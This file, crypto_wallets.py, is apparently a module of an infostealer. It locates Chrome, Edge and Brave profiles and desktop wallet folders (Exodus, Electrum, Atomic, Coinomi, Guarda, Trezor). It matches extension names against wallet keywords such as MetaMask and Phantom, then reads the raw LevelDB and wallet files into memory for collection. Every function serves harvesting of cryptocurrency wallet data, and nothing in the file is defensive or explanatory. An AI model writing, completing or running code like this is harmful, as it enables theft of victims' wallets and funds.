# crypto_wallets.py
import os, json
from config import LOCAL, APPDATA

WALLET_EXTS = {
    "chrome": os.path.join(LOCAL, "Google", "Chrome", "User Data"),
    "edge": os.path.join(LOCAL, "Microsoft", "Edge", "User Data"),
    "brave": os.path.join(LOCAL, "BraveSoftware", "Brave-Browser", "User Data"),
}

DESKTOP = {
    "exodus":    os.path.join(APPDATA, "Exodus"),
    "electrum":  os.path.join(APPDATA, "Electrum"),
    "atomic":    os.path.join(APPDATA, "atomic"),
    "coinomi":   os.path.join(APPDATA, "Coinomi"),
    "guarda":    os.path.join(APPDATA, "Guarda"),
    "trezor":    os.path.join(APPDATA, "Trezor"),
}

WALLET_KEYWORDS = [
    "metamask", "phantom", "trust", "coinbase", "binance",
    "exodus", "electrum", "atomic", "coinomi", "wallet",
    "tronlink", "keplr", "rabby", "okx", "ton", "xdefi"
]

def collect_extension_wallets():
    out = {}
    for name, ud in WALLET_EXTS.items():
        if not os.path.isdir(ud):
            continue
        for d in os.listdir(ud):
            prof = os.path.join(ud, d)
            ext_dir = os.path.join(prof, "Local Extension Settings")
            if not os.path.isdir(ext_dir):
                continue
            for e in os.listdir(ext_dir):
                low = e.lower()
                if any(k in low for k in WALLET_KEYWORDS):
                    out[f"{name}_{e}"] = _read_lvl(ext_dir, e)
    return out

def _read_lvl(root, ext):
    # LevelDB — читаем сырые байты как есть
    p = os.path.join(root, ext)
    files = {}
    if not os.path.isdir(p):
        return files
    for fn in os.listdir(p):
        fp = os.path.join(p, fn)
        if os.path.isfile(fp):
            try:
                files[fn] = open(fp, "rb").read()
            except Exception:
                pass
    return files

def collect_desktop_wallets():
    out = {}
    for name, path in DESKTOP.items():
        if not os.path.isdir(path):
            continue
        files = {}
        for root, _, fns in os.walk(path):
            for fn in fns:
                fp = os.path.join(root, fn)
                rel = os.path.relpath(fp, path)
                try:
                    files[rel] = open(fp, "rb").read()
                except Exception:
                    pass
        out[name] = files
    return out
